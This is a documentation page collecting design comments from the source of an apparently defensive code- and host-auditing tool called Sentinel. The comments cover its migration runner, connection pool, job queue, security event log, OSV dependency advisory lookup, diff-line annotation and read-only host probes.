 *   websearch_to_tsquery understands what people actually type into a search
 *   box: quoted phrases, OR, and a leading minus to exclude. It also never
 *   throws on malformed input, which matters because this string comes
 *   straight from a query parameter. to_tsquery WOULD throw on a stray
 *   parenthesis, turning a typo into a 500.
 *
 * WHY ts_rank READS THE WEIGHTS
 *   Migration 160 weights the summary above the category above the remedy, so
 *   a finding whose REMEDY mentions "injection" in passing cannot outrank one
 *   that actually is an injection.
 *
 * WHY ts_headline
 *   It returns the matching fragment with the hit marked, so a result list
 *   shows WHY each row matched rather than making the reader guess.
 */
```

**Line 663** 

```
/**
 * The categories seen so far, most common first.
 *
 * A search box with no idea what is in the corpus is a guessing game. This is
 * what lets the interface offer real starting points instead.
 */
```

## src/server/02-data/migrate.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.3  THE MIGRATION RUNNER - applies db/migrations, once each, in order
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Reads db/migrations/*.sql in filename order, skips the ones already
 *    recorded as applied, and runs the rest.
 *
 *  WHY THE BOOKKEEPING TABLE IS CREATED HERE AND NOT BY A MIGRATION
 *    The table that records which migrations have run cannot itself be
 *    recorded by one. It has to exist before the first migration is
 *    considered, so the runner creates it. This is the one piece of schema
 *    that is not in db/migrations, and the reason is unavoidable rather than
 *    stylistic.
 *
 *  WHY EACH MIGRATION RUNS INSIDE A TRANSACTION
 *    PostgreSQL, unlike MySQL and Oracle, can roll back DDL. So a migration
 *    that creates three tables and fails on the third leaves NOTHING behind -
 *    not two tables and a puzzle.
 *
 *    That property is worth more than it sounds. A half-applied migration is
 *    the worst state a database can be in: the runner thinks it did not run,
 *    re-running it fails because half its objects exist, and someone has to
 *    work out by hand which half.
 *
 *    The version row is inserted inside the same transaction as the work, so
 *    "the migration ran" and "the migration is recorded" cannot disagree.
 *
 *  WHY IT REFUSES TO RUN A FILE THAT CHANGED
 *    Each applied migration's checksum is stored. If the file on disk no
 *    longer matches, the runner stops.
 *
 *    Migrations are forward-only: a file that has run anywhere is never
 *    edited. Editing one means the developer who ran the old version and the
 *    developer who ran the new one have different databases, both believe
 *    they are up to date, and nothing will ever tell them otherwise. This
 *    check turns that silent divergence into a loud failure.
 *
 *  EDIT THIS FILE WHEN
 *    - migrations should live somewhere other than db/migrations
 *    - you need a down-migration mechanism (read the note at the bottom first)
 */
```

**Line 57** 

```
/** The runner's own table. Created before anything is considered. */
```

**Line 73** 

```
/**
 * Apply everything not yet applied.
 *
 * Returns one row per migration file, so a caller can report what happened
 * rather than guessing from the absence of an exception.
 */
```

**Line 88** 

```
// Sorted by filename, which is why they are numbered. The numbering encodes
```

**Line 89** 

```
// foreign key dependency order: a table is created only after everything it
```

**Line 90** 

```
// references. See db/README.md.
```

**Line 119** 

```
// The migration and the record of it, in one transaction. Either both
```

**Line 120** 

```
// happen or neither does.
```

**Line 134** 

```
/** Versions applied, in order. For the doctor and the startup banner. */
```

**Line 143** 

```
/**
 * ON THE ABSENCE OF DOWN MIGRATIONS
 *
 *   There is no rollback mechanism here, and that is a decision rather than
 *   an omission.
 *
 *   A down migration is only honest when it can restore what was lost. For
 *   CREATE TABLE it can - drop it. For "DROP COLUMN offending_code" it cannot:
 *   the data is gone, and a down migration that recreates the column pretends
 *   otherwise. Teams that write them tend to discover the pretence during the
 *   incident where they finally try to use one.
 *
 *   The honest alternative is what this runner does: go forward. If 090 was
 *   wrong, 140 fixes it, and the fix is a migration like any other - reviewed,
 *   checksummed, and applied in order.
 *
 *   Development is the case where reversing genuinely helps, and db/rebuild.sql
 *   covers it by dropping everything so the sequence can be replayed from
 *   scratch. That is a real reset, not a simulated one.
 */
```

## src/server/02-data/pool.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.2  THE CONNECTION POOL - the one way into PostgreSQL
 * ===========================================================================
 *
 *  WHERE THIS SITS IN THE LAYERING
 *    It is numbered 02, the same as observability, because it is a SIBLING of
 *    it rather than a layer above or below. The rule this codebase follows is
 *    that a module at layer N may import layers 1..N and never N+1. Two
 *    directories can share a number as long as neither imports the other.
 *
 *    So this file deliberately does NOT import siem (2.1). A pool's job is to
 *    hand out connections and report failures; deciding that a failure is a
 *    security event is somebody else's judgement, made one layer up. Keeping
 *    that decision out of here is what lets both live at layer 2 - and it
 *    also means the pool can be unit tested without a logger.
 *
 *  WHY A POOL AND NOT A CONNECTION
 *    Opening a PostgreSQL connection is expensive: a TCP handshake, then
 *    authentication, then the server forks a whole backend process for it.
 *    Doing that per request would add tens of milliseconds to every call and
 *    would let a burst of traffic exhaust the server's connection slots.
 *
 *    A pool opens a small number once and lends them out. A request borrows a
 *    connection, uses it, and returns it. Think of a library's reference
 *    section rather than buying a new copy of the book each time.
 *
 *  WHY max IS SMALL
 *    The instinct is to raise it under load. It is the wrong instinct.
 *    PostgreSQL runs a process per connection, so 500 connections means 500
 *    processes competing for the same CPUs and the same disk. Throughput goes
 *    DOWN. A pool a little larger than the core count, with requests queueing
 *    briefly for a connection, beats a huge pool thrashing the database.
 *
 *  EDIT THIS FILE WHEN
 *    - the pool size or timeouts need tuning
 *    - TLS settings change for a managed database
 */
```

**Line 44** 

```
/**
 * The pool, built on first use.
 *
 * NOT built at import time, on purpose. That rule was learned the hard way:
 * the Supabase client used to be constructed when its module was imported,
 * which meant importing anything that transitively reached it threw
 * "supabaseUrl is required." before the startup check could print a message
 * explaining what was actually wrong. See src/server/__tests__/startup.test.ts.
 *
 * IMPORTING A MODULE MUST NOT DO ANYTHING.
 */
```

**Line 61** 

```
// A little above the core count. See the note above on why bigger is
```

**Line 62** 

```
// usually slower rather than faster.
```

**Line 65** 

```
// Close a connection that has sat unused this long. Managed databases and
```

**Line 66** 

```
// load balancers drop idle connections silently; letting the pool hold one
```

**Line 67** 

```
// past that point means a request eventually borrows a dead socket.
```

**Line 70** 

```
// Fail fast when the database is unreachable. Without this the request
```

**Line 71** 

```
// hangs until the client gives up, and the user sees nothing at all
```

**Line 72** 

```
// rather than an error - which is strictly worse.
```

**Line 76** 

```
// An idle connection can fail for reasons no query caused - the server
```

**Line 77** 

```
// restarted, the network dropped it. Node's default for an unhandled 'error'
```

**Line 78** 

```
// event on an EventEmitter is to CRASH THE PROCESS, so this handler is not
```

**Line 79** 

```
// optional politeness. The pool discards the broken connection itself; this
```

**Line 80** 

```
// exists so that discarding it does not take the server down.
```

**Line 88** 

```
/** True when a database is configured at all. */
```

**Line 93** 

```
/** Run a query. Thin wrapper, kept so callers never touch the pool directly. */
```

**Line 102** 

```
/**
 * Run several statements as ONE transaction.
 *
 * WHY THIS EXISTS AS A HELPER RATHER THAN AS A PATTERN TO REMEMBER
 *   A transaction that is opened and never closed holds its locks until the
 *   connection is returned or dies, and every other request wanting those
 *   rows waits behind it. The failure mode is the whole service appearing to
 *   hang, and the cause is one missing ROLLBACK in an error path.
 *
 *   Writing it once here means no caller can forget it. The finally block is
 *   what guarantees the connection is released even if COMMIT itself throws.
 *
 *   Nested calls are not supported and are not needed - PostgreSQL has
 *   savepoints for that, and nothing here wants them yet.
 */
```

**Line 127** 

```
// Rolling back can itself fail if the connection has already died. That
```

**Line 128** 

```
// must not replace the ORIGINAL error, which is the one that explains
```

**Line 129** 

```
// what actually went wrong.
```

**Line 133** 

```
/* the original error below is the one worth reporting */
```

**Line 141** 

```
/** Close the pool. For tests and for a clean shutdown. */
```

## src/server/02-data/queue.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.6  THE JOB QUEUE - audits that survive a restart
 * ===========================================================================
 *
 *  WHEN A QUEUE ACTUALLY EARNS ITS KEEP
 *    Not for one file. A single audit takes a few seconds, the caller is
 *    waiting for the answer, and holding the connection is the simplest thing
 *    that works. Putting that behind a queue would add polling, a status
 *    endpoint and a second failure mode to buy nothing.
 *
 *    It earns its keep for TWENTY files. A folder upload is minutes of work,
 *    and doing it in one request means:
 *      - the browser times out somewhere in the middle
 *      - a deploy or a crash loses everything already paid for
 *      - one provider hiccup on file 11 abandons files 12 to 20
 *      - nobody can see how far along it is
 *
 *    So /api/audit stays synchronous and a BATCH goes through here. That
 *    split is the design, not a compromise.
 *
 *  WHY pg-boss AND NOT REDIS
 *    pg-boss keeps its queues in the PostgreSQL this system already runs.
 *    Redis would be a second datastore to install, secure, back up, monitor
 *    and pay for - and it would introduce a state store that can disagree
 *    with the database about what happened.
 *
 *    Here a job and the inspection it produces commit to the SAME database,
 *    so "the job says done but no inspection exists" is not a state that can
 *    occur. That is worth more than the throughput Redis would add to a
 *    workload measured in tens of jobs an hour.
 *
 *  WHAT THE QUEUE GIVES THAT A LOOP DOES NOT
 *    - retries with exponential backoff, so a 503 waits rather than fails
 *    - durability: a job half-done at restart is picked up again
 *    - visibility: how many are queued, running, failed
 *    - one worker at a time, so twenty files cannot stampede the provider
 *
 *  EDIT THIS FILE WHEN
 *    - retry policy or concurrency changes
 *    - a second kind of job is added (a scanner run, in Phase 5)
 */
```

**Line 60** 

```
/**
 * The queue, started on first use.
 *
 * Not at import time, for the same reason as everything else in this codebase:
 * importing a module must not open a connection, run migrations, or decide
 * anything. pg-boss creates its own schema on start(), which is emphatically
 * work.
 */
```

**Line 72** 

```
// Concurrent callers must not each start their own instance - pg-boss would
```

**Line 73** 

```
// then run several maintenance loops against the same tables.
```

**Line 77** 

```
// pg-boss keeps its tables in their own schema so they cannot collide
```

**Line 78** 

```
// with this project's, and `\dt` stays readable.
```

**Line 80** 

```
// A small pool of its own. It polls, so it should not compete for the
```

**Line 81** 

```
// application's connections.
```

**Line 85** 

```
// An error here would otherwise be an unhandled rejection, which in modern
```

**Line 86** 

```
// Node ends the process - the whole server taken down by the job queue's
```

**Line 87** 

```
// maintenance loop.
```

**Line 101** 

```
// Leave `starting` cleared so a later call can try again rather than
```

**Line 102** 

```
// returning a rejected promise for the life of the process.
```

**Line 112** 

```
/**
 * Retry policy.
 *
 * WHY EXPONENTIAL AND NOT A FIXED DELAY
 *   A fixed retry hammers a struggling provider at exactly the moment it is
 *   least able to cope, and turns one bad minute into a sustained load
 *   problem. Backing off gives it room to recover.
 *
 * WHY ONLY THREE ATTEMPTS
 *   Most audit failures are not transient - a bad key, a wrong model name, a
 *   payload the provider refuses. Retrying those is spending money to fail
 *   more slowly. Three covers a genuine blip; anything beyond it needs a
 *   person.
 */
```

**Line 130** 

```
// A job that outlives this is stuck, not slow. Without it a crashed worker
```

**Line 131** 

```
// leaves a job "active" for ever and nothing ever picks it up again.
```

**Line 135** 

```
/** Enqueue one audit. Returns the job id, or null when there is no queue. */
```

**Line 142** 

```
/**
 * Start consuming audit jobs.
 *
 * WHY localConcurrency IS ONE BY DEFAULT
 *   Twenty files arriving at once must not become twenty simultaneous calls
 *   to a provider that rate limits, nor twenty simultaneous claims on a
 *   budget. One at a time is slower and is the correct default; raise it only
 *   after measuring, and only if the provider tolerates it.
 */
```

**Line 162** 

```
// Throwing is how a job is FAILED, which is what triggers the retry.
```

**Line 163** 

```
// Swallowing errors here would mark it complete and the work would be
```

**Line 164** 

```
// silently lost.
```

**Line 172** 

```
/**
 * Live counts by state.
 *
 * WHY THIS QUERIES THE JOB TABLE INSTEAD OF CALLING getQueue()
 *   pg-boss's getQueue() returns counts maintained by its periodic
 *   monitoring pass, not a live read. That is fine for a metrics graph and
 *   wrong for a status endpoint: a caller polling "is my batch done" would
 *   see queued: 0 while six jobs sat waiting, and reasonably conclude the
 *   work had vanished.
 *
 *   So this reads the state directly. It couples to pg-boss's table layout,
 *   which is a real cost and the reason the call is wrapped: if a future
 *   version moves the table, this falls back to the snapshot counts rather
 *   than failing the endpoint.
 */
```

**Line 211** 

```
// created + retry are both "waiting"; retry is waiting out a BACKOFF,
```

**Line 212** 

```
// which is the system working as designed rather than a problem, so it
```

**Line 213** 

```
// is reported separately.
```

**Line 229** 

```
// Named so a caller can tell a stale snapshot from a live read rather
```

**Line 230** 

```
// than having to guess why the numbers look wrong.
```

**Line 236** 

```
/** Shut down cleanly. For tests and for a graceful stop. */
```

**Line 239** 

```
// graceful: let a job that is mid-flight finish rather than killing it
```

**Line 240** 

```
// partway and relying on the retry to clean up.
```

## src/server/02-observability/siem.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  2.1  SIEM - the structured security event log
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Records every security-relevant thing that happens as a structured JSON
 *    record: severity, event name, IP, request id, and free-form details.
 *
 *  WHY STRUCTURED AND NOT PROSE
 *    "Blocked 1.2.3.4 for too many requests" is readable but not searchable.
 *    A record with named fields can be filtered, counted, and alerted on.
 *    SIEM stands for Security Information and Event Management - the category
 *    of tool that consumes exactly this shape.
 *
 *  USED BY
 *    Nearly every module. This is the one dependency that points everywhere,
 *    which is why it sits alone in its own layer and imports nothing.
 *
 *  THE SCALE NOTE THIS FILE USED TO CARRY, NOW ACTED ON
 *    "An in-memory ring buffer is a single-instance debug aid, not an audit
 *     trail - it is lost on restart and invisible to other instances. Ship to
 *     a real sink and keep this only as a local tail."
 *
 *    That is exactly what happens now. The ring buffer and the console output
 *    remain, as the local tail; a registered SINK durably records every event
 *    in the guard_event table (migration 080).
 *
 *  WHY A REGISTERED SINK AND NOT A DIRECT DATABASE CALL
 *    This file would have to import 02-data to write to PostgreSQL, and
 *    02-data is a SIBLING layer, not a lower one. Two directories may share a
 *    layer number only while neither imports the other; the moment this file
 *    imported the pool, the rule that keeps this tree acyclic would be a rule
 *    with an exception in it.
 *
 *    So the dependency is inverted. This file knows nothing about databases:
 *    it offers registerSink() and calls whatever it is given. 08-app wires the
 *    PostgreSQL sink at startup, because composing the application is exactly
 *    what the top layer is for.
 *
 *    The payoff beyond tidiness: this module still has ZERO dependencies, so
 *    it can be tested without a database, and a second sink - a file, a
 *    hosted log service - is an addition rather than an edit.
 *
 *  WHY siem() IS STILL SYNCHRONOUS
 *    It is called from dozens of places, several of them synchronous, and
 *    recording an event must never make a caller wait or fail. Sinks are
 *    invoked fire-and-forget: a sink that throws is reported and dropped, and
 *    the request continues. Losing a log line is bad; failing a security
 *    check because logging was slow is worse.
 *
 *  EDIT THIS FILE WHEN
 *    - you want events sent somewhere other than stdout
 *    - MAX_LOG needs raising (memory cost is roughly 1 KB per event)
 */
```

**Line 70** 

```
/** The ring buffer. Exported read-only for the dashboard route (7.6). */
```

**Line 73** 

```
/**
 * A destination for events, beyond the console and the ring buffer.
 *
 * Returns a promise that is never awaited by the caller of siem(). A sink is
 * responsible for its own failures and must not throw synchronously.
 */
```

**Line 83** 

```
/** Add a destination. Called once at startup by 08-app. */
```

**Line 88** 

```
/** Remove every sink. For tests, so one test's sink cannot leak into another. */
```

**Line 100** 

```
/**
 * Record one security event.
 *
 * Runs in O(1): a push, and a shift only once the buffer is full.
 */
```

**Line 124** 

```
// Fire-and-forget, deliberately. A slow or broken sink must not delay a
```

**Line 125** 

```
// request or turn a logged event into a failed one. The catch is not
```

**Line 126** 

```
// optional politeness: an unhandled rejection crashes the process in modern
```

**Line 127** 

```
// Node, so a database blip would take the server down through the LOGGER.
```

## src/server/03-detect/dependency.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.11  DEPENDENCY ADVISORIES - the vulnerabilities nobody wrote
 * ===========================================================================
 *
 *  WHY THIS MATTERS MORE THAN THE CODE AUDIT
 *    Most vulnerabilities in a modern application are not in the code its
 *    authors wrote. They are in the hundreds of packages underneath it, most
 *    of which nobody chose, appear in no manifest, and were pulled in because
 *    something else wanted them.
 *
 *    A language model cannot find these. Not because it is bad at reading,
 *    but because the information is not in the file: knowing that lodash
 *    4.17.15 is affected by CVE-2020-8203 requires a published advisory
 *    database, not reasoning. Asking a model produces a confident guess from
 *    whenever its training stopped, which is the worst of both worlds - it
 *    sounds authoritative and it is out of date by construction.
 *
 *  WHY OSV
 *    Open Source Vulnerabilities is Google's aggregator: it pulls in GitHub
 *    Security Advisories, PyPA, RustSec, the Go database and others under one
 *    schema. It is free, needs no key, and does the version-range matching
 *    server-side - which is the part everyone gets wrong, because "is 4.17.15
 *    inside >=4.0.0 <4.17.19" is deceptively hard once pre-release tags,
 *    epochs and ecosystem-specific ordering are involved.
 *
 *    Findings from here are confidence 'certain'. A published advisory naming
 *    an affected range, matched by the database that maintains it, is not an
 *    opinion.
 *
 *  THE PRIVACY PROBLEM, WHICH IS REAL AND IS NOT GLOSSED OVER
 *    Checking dependencies means sending a list of them to a third party.
 *    That list is not nothing: it identifies the frameworks, the database
 *    driver, the auth library and the payment provider of whoever is being
 *    audited, and for a private repository that is information the owner
 *    probably assumed stayed private.
 *
 *    So:
 *      - it is OFF by default, and turned on with DEPENDENCY_SCAN=true
 *      - only names and versions are sent, never the lockfile, never a path,
 *        never repository or file names
 *      - the request carries no identifier, so queries cannot be correlated
 *        into a profile of one caller over time
 *
 *    A security tool that quietly exfiltrates its users' dependency graph to
 *    a third party would be a poor advertisement for itself, whatever the
 *    benefit.
 *
 *  EDIT THIS FILE WHEN
 *    - a new ecosystem is supported (3.10 parses it, this maps it)
 */
```

**Line 61** 

```
/** Off unless explicitly enabled. See the privacy note above. */
```

**Line 64** 

```
/**
 * OSV accepts up to 1000 queries per batch. This is far lower on purpose: a
 * smaller batch fails smaller, retries cheaper, and keeps one slow request
 * from stalling a whole audit.
 */
```

**Line 90** 

```
/**
 * Map an advisory to one of the five severities the schema permits.
 *
 * Three sources, in descending order of how checkable they are:
 *
 *   1. a CVSS vector from OSV, scored with the published formula (L.9)
 *   2. the same, fetched from NVD when OSV had none and a key is configured
 *   3. the named level a database assigned, which cannot be recomputed
 *
 * Returns the score alongside the severity so the finding can show its
 * working. A severity nobody can check is an assertion; a severity with the
 * vector it came from is evidence.
 */
```

**Line 107** 

```
// CVSS FIRST NOW, WHERE THE NAMED LEVEL USED TO WIN.
```

**Line 108** 

```
//
```

**Line 109** 

```
//   The old order preferred database_specific.severity "because it is what
```

**Line 110** 

```
//   a human assigned". That was a reasonable instinct and it was backwards
```

**Line 111** 

```
//   once the formula existed: the named level is a four-way band somebody
```

**Line 112** 

```
//   derived FROM the vector, so preferring it threw away the precision of
```

**Line 113** 

```
//   the thing it was derived from. A 7.0 and an 8.9 are both "High"; only
```

**Line 114** 

```
//   one of them is nearly Critical.
```

**Line 115** 

```
//
```

**Line 116** 

```
//   The vector is also the auditable artefact. "9.8" can be recomputed by
```

**Line 117** 

```
//   anybody from a string this tool can show them; "High" cannot be
```

**Line 118** 

```
//   checked at all.
```

**Line 131** 

```
// An advisory with NO severity information becomes MEDIUM, not LOW.
```

**Line 132** 

```
// Absence of a rating is not evidence of harmlessness, and defaulting
```

**Line 133** 

```
// downward would bury real advisories under the fold.
```

**Line 137** 

```
/** The first fixed version OSV knows about, for the remediation line. */
```

**Line 149** 

```
/** Prefer the CVE alias: it is the identifier people can look up anywhere. */
```

**Line 171** 

```
/**
 * Ask OSV which of these dependencies have advisories.
 *
 * Two round trips by design. querybatch answers "which of these has
 * anything" for a hundred packages at once but returns only identifiers;
 * the details come from a second call, made ONLY for the ones that matched.
 * On a clean lockfile that second call never happens, which is the common
 * case and the one worth optimising.
 */
```

**Line 189** 

```
// Names and versions. Nothing else leaves this machine.
```

**Line 207** 

```
// One advisory that will not load must not lose the other
```

**Line 208** 

```
// findings in the batch. A partial answer is worth more than an
```

**Line 209** 

```
// error, and the ones that did load are still true.
```

**Line 235** 

```
/**
 * One advisory, reduced to the parts a finding needs, with the hard and
 * network-touching work already done: the CVSS scoring, the optional NVD
 * fetch, and the KEV lookup.
 *
 * WHY THIS IS EXTRACTED
 *   The host package scan (3.18) checks installed pip and npm packages against
 *   the same OSV database this file checks a lockfile against. The version-
 *   matching, severity derivation, NVD fallback and KEV lookup are identical
 *   and subtle; only the sentence that describes WHERE the package came from
 *   differs. Sharing the assessment keeps one place to get the scoring right,
 *   and lets each caller write its own prose.
 */
```

**Line 249** 

```
/** The CVE alias where there is one, else the OSV id. */
```

**Line 251** 

```
/** First fixed version OSV knows, for the remediation line. */
```

**Line 254** 

```
/** The KEV entry when CISA lists this as actively exploited, else null. */
```

**Line 256** 

```
/** " CVSS 9.8 Critical (vector)." or "" - the evidence, in the finding. */
```

**Line 258** 

```
/** " CISA lists this as actively exploited..." or "". */
```

**Line 266** 

```
// NVD only when OSV gave nothing, and only when a key is configured. See
```

**Line 267** 

```
// 3.12: a second network request in the middle of an audit somebody is
```

**Line 268** 

```
// waiting on, asked for the minority of advisories that actually need it.
```

**Line 279** 

```
// KEV is about the world, not about the code: is anybody exploiting this
```

**Line 280** 

```
// right now. See 3.11 for why that cannot be folded into severity.
```

**Line 295** 

```
/** How many packages were actually checked, for the report. */
```

**Line 300** 

```
/**
 * Scan a lockfile for known-vulnerable dependencies.
 *
 * Returns an empty result rather than throwing when the scan is disabled, the
 * file is not a lockfile, or OSV is unreachable. A dependency check is an
 * enhancement to an audit, and an audit that fails entirely because a third
 * party is down would be a worse tool than one that says nothing.
 */
```

**Line 341** 

```
// The CVSS scoring, NVD fallback and KEV lookup, shared with the host
```

**Line 342** 

```
// package scan (3.18) so there is one place to get them right.
```

**Line 350** 

```
// CWE-1395 is the catalogue's own entry for depending on a
```

**Line 351** 

```
// vulnerable third-party component, which is the weakness here - the
```

**Line 352** 

```
// specific flaw inside the dependency is the advisory's business.
```

**Line 358** 

```
// CISA's required action is a real obligation for US federal
```

**Line 359** 

```
// agencies and a strong hint for everybody else. It is quoted
```

**Line 360** 

```
// rather than paraphrased.
```

**Line 365** 

```
// A published advisory naming an affected range, matched by the
```

**Line 366** 

```
// database that maintains it. Nothing was judged.
```

## src/server/03-detect/diff.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.12  DIFFS - which lines this pull request actually touched
 * ===========================================================================
 *
 *  WHY THIS EXISTS
 *    The webhook used to audit whole files. On a one-line change that means
 *    re-reading two thousand lines and reporting every problem in them at
 *    whoever made the one-line change.
 *
 *    That is not a cosmetic annoyance, it is the thing that gets a review bot
 *    turned off. A reviewer who opens a pull request and finds forty comments
 *    about code they did not write stops reading the comments, including the
 *    one about the credential they just committed.
 *
 *  THE RULE
 *    Audit the whole file - context matters, and a vulnerability introduced
 *    on line 12 may only be reachable because of line 400. But ANNOTATE only
 *    inside the changed hunks. Findings outside them are still recorded in
 *    the database, still visible in the interface, and simply not pushed at
 *    somebody who did not cause them.
 *
 *    So this module answers exactly one question: for this file, which line
 *    numbers in the NEW version did this diff touch?
 *
 *  ON THE FORMAT
 *    A unified diff hunk header looks like:
 *
 *        @@ -14,7 +14,9 @@ function findUser(email) {
 *              ^^^^^^ old        ^^^^^^ new
 *
 *    Only the new-side numbers matter: GitHub anchors a review comment to a
 *    line in the file as it will exist after merge. The old side is what the
 *    line used to be, which is not where a comment goes.
 *
 *    A count can be omitted, meaning 1: "@@ -0,0 +1 @@" is a new file with a
 *    single line. Missing that reads the count as NaN, and every comparison
 *    against NaN is false, so the hunk silently contributes nothing.
 */
```

**Line 42** 

```
/** Path in the new version. Absent for a deletion, which has nothing to annotate. */
```

**Line 44** 

```
/** Line numbers in the NEW file that this diff added or modified. */
```

**Line 48** 

```
/** A hunk header, or null if this is not one. */
```

**Line 50** 

```
// @@ -oldStart,oldCount +newStart,newCount @@ optional trailing context
```

**Line 56** 

```
// An omitted count means one line, NOT zero and not NaN.
```

**Line 61** 

```
/**
 * Parse a unified diff into the set of new-side lines each file changed.
 *
 * Only ADDED and CONTEXT lines advance the new-side counter, because deleted
 * lines do not exist in the new file. Only ADDED lines are recorded as
 * changed: annotating an unchanged context line would put a comment on code
 * the author did not touch, which is the failure this module exists to
 * prevent.
 */
```

**Line 76** 

```
// +++ b/path names the file in the NEW version. --- a/path is the old
```

**Line 77** 

```
// name, which is wrong after a rename.
```

**Line 79** 

```
//, "");
```

**Line 81** 

```
// /dev/null on the new side means the file was deleted. There is
```

**Line 82** 

```
// nothing to annotate in a file that will not exist.
```

**Line 101** 

```
// "+++" is a header, already handled above. A single "+" is an addition.
```

**Line 108** 

```
// A deletion consumes an old-side line and no new-side line.
```

**Line 111** 

```
// "\ No newline at end of file" is a note about the previous line, not a
```

**Line 112** 

```
// line of its own. Counting it shifts every subsequent line number by
```

**Line 113** 

```
// one, which puts every later comment in the wrong place.
```

**Line 116** 

```
// Context: unchanged, present in both, advances the new-side counter.
```

**Line 123** 

```
/**
 * Keep only the findings that sit inside changed lines.
 *
 * A finding with NO line number cannot be placed, so it is dropped from the
 * annotations rather than guessed at. It is still recorded in the database -
 * this decides what gets pushed at a reviewer, not what gets stored.
 */
```

## src/server/03-detect/host/audit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.19  THE HOST DETECTOR - one audit of the machine Sentinel runs on
 * ===========================================================================
 *
 *  WHAT THIS TIES TOGETHER
 *    Three modules do the work and hold no opinion about each other:
 *      3.15 facts.ts      reads the machine, judges nothing
 *      3.17 posture.ts    judges the facts, reads nothing
 *      3.18 packages.ts   checks the installed packages against OSV
 *    This composes them into the single result the route (7.13) returns: one
 *    list of findings, ranked by expected loss exactly like every other
 *    detector, plus the gaps - the checks that could not run - kept beside the
 *    findings rather than dropped.
 *
 *  WHY THE GAPS RIDE ALONGSIDE THE FINDINGS
 *    A host audit's most dangerous failure is looking clean because it was
 *    blindfolded: ufw needed root, pip was not installed, the socket probe
 *    was denied. facts.ts already distinguishes absent/denied/failed from a
 *    clean result; this preserves that all the way to the response, so the
 *    operator reads "nothing wrong that I could see, and here is what I could
 *    not see" rather than a false all-clear.
 *
 *  ONE GATHER, TWO CONSUMERS
 *    The facts are gathered once and handed to both the posture checks and the
 *    package scan. Probing the machine twice would be slower and could even
 *    disagree with itself if something changed between passes.
 *
 *  DETECTOR = 'host', AND WHY THAT IS ITS OWN SOURCE
 *    Every finding here carries detector 'host', an independent source from
 *    the lockfile 'dependency' scan even where the CWE matches. Phase 11
 *    corroboration treats agreement between independent detectors as evidence,
 *    so keeping host distinct from dependency is what lets "the lockfile and
 *    the installed copy both flag this" mean something later. It is also the
 *    shape a fifth detector (the planned flipper source, see
 *    docs/flipper-integration.md sec 6) slots into unchanged.
 *
 *  EDIT THIS FILE WHEN
 *    - a new host check module is added (compose it in, merge its findings and
 *      gaps, leave the ranking to byRisk)
 */
```

**Line 50** 

```
/** Checks that could not run, so a blind spot is never a silent pass. */
```

**Line 52** 

```
/** Plain facts worth showing even when nothing is wrong with them. */
```

**Line 56** 

```
/**
 * Run the whole host audit.
 *
 * `facts` is injectable so the composition can be tested against a machine
 * written down in a fixture rather than the one the test happens to run on -
 * the same reason posture.ts takes facts rather than reading them. In
 * production it is omitted and the facts are gathered here, once.
 */
```

**Line 85** 

```
/**
 * Every command and file this audit can touch, in full.
 *
 * The route shows this so an operator can read the exact set before enabling
 * the feature - the same promise everyPermittedCommand() makes for scanners
 * (3.14). It is the fixed set, not an example of it: there is no caller input
 * anywhere in the host audit, so this list is complete by construction.
 */
```

## src/server/03-detect/host/facts.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  3.15  HOST FACTS - reading this machine, and nothing else
 * ===========================================================================
 *
 *  WHAT THIS IS FOR
 *    Sentinel audits source code and, since 3.14, scans other hosts. Neither
 *    of those looks at the machine it is running on, which on a Kali laptop
 *    is the machine most worth looking at: it holds the provider key, the
 *    database password, and whatever ports the last afternoon of experiments
 *    left listening.
 *
 *    This module gathers facts. It makes no judgements at all - that is
 *    posture.ts - because the two failure modes are different and mixing them
 *    hides both. A probe that could not run is a gap in the evidence; a check
 *    that found nothing is a clean result. Conflating them produces a report
 *    that looks green because it was blindfolded.
 *
 *  ===========================================================================
 *  THE SAFETY MODEL: THERE IS NO INPUT
 *  ===========================================================================
 *    3.14 removed caller-supplied flags and kept one substitution, the scan
 *    target. This removes even that. Every probe below is a fixed argument
 *    vector or a fixed absolute path, decided at authoring time. The route
 *    that calls this accepts no parameters, so there is no string anywhere in
 *    this feature that a request can influence.
 *
 *    That is a property worth more than any amount of validation: the set of
 *    commands this feature can run is printed in full by
 *    everyPostureProbe(), and a reader can check it against this file.
 *
 *  EVERYTHING IS READ-ONLY
 *    No probe writes, installs, enables, or changes a setting. The worst a
 *    bug here can do is read a file the operator can already read - this runs
 *    as the server's own user and gains nothing it did not already have.
 *
 *  UNKNOWN IS A RESULT, AND IT IS NOT A PASS
 *    ufw needs root to answer. pip may not be installed. In a container half
 *    of this is meaningless. Each probe therefore reports absent, denied or
 *    failed as a distinct state, and the report shows them - because a
 *    security tool that silently skips a check it could not run is telling
 *    you the machine is fine when it has no idea.
 *
 *  EDIT THIS FILE WHEN
 *    - a probe is added (add it here AND to everyPostureProbe's output)
 */
```

**Line 52** 

```
/** Why a probe produced no data. Never collapsed into "no findings". */
```

**Line 57** 

```
/** Present only when status is "ok". */
```

**Line 59** 

```
/** One sentence naming what stopped it, for the report. */
```

**Line 63** 

```
/**
 * Every command this feature can run, in full.
 *
 * Fixed vectors, so this list IS the set - not an example of it. The same
 * promise everyPermittedCommand() makes for scanners in 3.14.
 */
```

**Line 77** 

```
/** Files read whole. Absolute, fixed, and all of them world-readable by design. */
```

**Line 84** 

```
/** For the operator, and for the report. Nothing here is assembled at runtime. */
```

**Line 95** 

```
/** Kill anything that has not answered by now. A probe is not a workload. */
```

**Line 98** 

```
/**
 * Run one fixed vector.
 *
 * execFile with an array and shell:false, exactly as 3.6 and 3.14 require.
 * The environment is stripped to PATH: a probe has no business reading
 * DATABASE_URL, and a tool that dumps its environment on a crash should find
 * nothing worth having.
 */
```

**Line 126** 

```
// ufw and some ss fields need root. That is a gap in the evidence,
```

**Line 127** 

```
// not a failure of the machine, and it is reported as one.
```

